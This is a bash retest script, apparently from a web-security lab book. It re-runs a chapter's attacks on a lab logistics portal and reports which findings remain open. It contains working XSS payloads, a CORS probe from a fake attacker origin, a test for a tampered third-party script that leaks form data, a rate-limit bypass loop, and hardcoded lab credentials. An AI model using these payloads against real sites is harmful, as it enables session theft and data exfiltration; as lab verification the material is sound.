#!/bin/bash
# retest.sh: tries the attack behind each of Chapter 18's findings
# again, in a real browser where it needs one, and says whether it
# still works. Run it from corvane-lab/lab on your computer:
#   ../scripts/ch18/retest.sh
# It puts back anything it changes: the carrier note on CVN-2612-06365,
# the map widget, and the wrong postcodes a fixed portal counts against
# that reference. LAB ONLY.
K() { docker exec -w /root/ch18 kali bash -c "$1"; }
P=https://portal.corvane.example
AUTH="Authorization: Bearer skl-test-84897560a08f1ef039a5016b8662e4ce"
report() {  # report ID "what" OPEN|FIXED "evidence"
  printf '%-4s %-36s %-6s %s\n' "$1" "$2" "$3" "$4"; }
alerted() { K "./victim.py --as ben '$1'" | grep -q "alert() said"; }
note() {    # note JSON-TEXT: the carrier's update, as the Partner API
  K "curl -s -o /dev/null -w '%{http_code}' -H '$AUTH' --json \
    '{\"status\": \"in_transit\", \"note\": $1}' \
    $P/partner/v1/shipments/CVN-2612-06365/events"; }
X='<img src=x onerror=alert(document.domain)>'
XU='%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E'

# F36: stored XSS in the carrier's note
code=$(note "\"Ready. $X\"")
alerted "$P/#/shipment/CVN-2612-06365" && s=OPEN || s=FIXED
report F36 "stored XSS, carrier note" $s "note $code"
note '"On vehicle <b>NF-2214</b>."' >/dev/null

# F37: reflected XSS in the short link
alerted "$P/t?ref=$XU" && s=OPEN || s=FIXED
report F37 "reflected XSS, /t?ref=" $s ""

# F38: DOM XSS in the "no shipments match" message
alerted "$P/#/shipments?q=$XU" && s=OPEN || s=FIXED
report F38 "DOM XSS, search message" $s ""

# F39: DOM XSS in the search box's value attribute
alerted "$P/#/shipments?q=Oslo%22%20autofocus%20onfocus%3D%22this.\
onfocus%3Dnull%3Balert(document.domain)" && s=OPEN || s=FIXED
report F39 "DOM XSS, search box attribute" $s ""

# F40: CORS answers any origin, with credentials
r=$(K "curl -s -o /dev/null -D - -H 'Origin: https://evil.example' \
  $P/api/me | grep -i '^access-control-allow-origin' | tr -d '\r'")
[ -n "$r" ] && s=OPEN || s=FIXED
report F40 "CORS reflects any origin" $s "${r:-no ACAO header}"

# F24: framing (clickjacking), the headers that would stop it
r=$(K "curl -s -o /dev/null -D - $P/ | grep -i -o \
  -e '^x-frame-options: [a-z]*' -e \"frame-ancestors '[a-z]*'\" | \
  paste -sd' ' -")
[ -n "$r" ] && s=FIXED || s=OPEN
report F24 "framing allowed (clickjacking)" $s \
  "${r:-no XFO, no frame-ancestors}"

# F41: a changed map widget, on the tracking page
../scripts/ch18/tamper-cdn.sh on >/dev/null
r=$(K "./victim.py --js \"const f = document.getElementById('f'); \
  f.ref.value = 'CVN-2612-06365'; f.postcode.value = '8210'; \
  f.requestSubmit(); return typeof Waymark\" $P/track")
../scripts/ch18/tamper-cdn.sh off >/dev/null
case "$r" in *"returned 'object'"*) s=OPEN ;; *) s=FIXED ;; esac
case "$r" in *stolen=*) w="ran, sent the form" ;;
             *"'object'"*) w="ran, sent nothing" ;; *) w="refused" ;; esac
report F41 "third-party script, no SRI" $s "changed widget $w"

# F42: the tracking page's limit of five tries
r=$(K "for i in 1 2 3 4 5 6 7; do curl -s -o /dev/null -w '%{http_code} ' \
  --json '{\"ref\": \"CVN-2612-06365\", \"postcode\": \"0000\"}' \
  $P/api/track; done")
case "$r" in *429*) s=FIXED ;; *) s=OPEN ;; esac
report F42 "tracking limit only in browser" $s "$r"
docker exec portal-docdb mongosh -u portal -p lab-docdb-2027 --quiet \
  --eval 'db.getSiblingDB("tracking").track_failures.deleteMany(
    {ref: "CVN-2612-06365"})' >/dev/null 2>&1
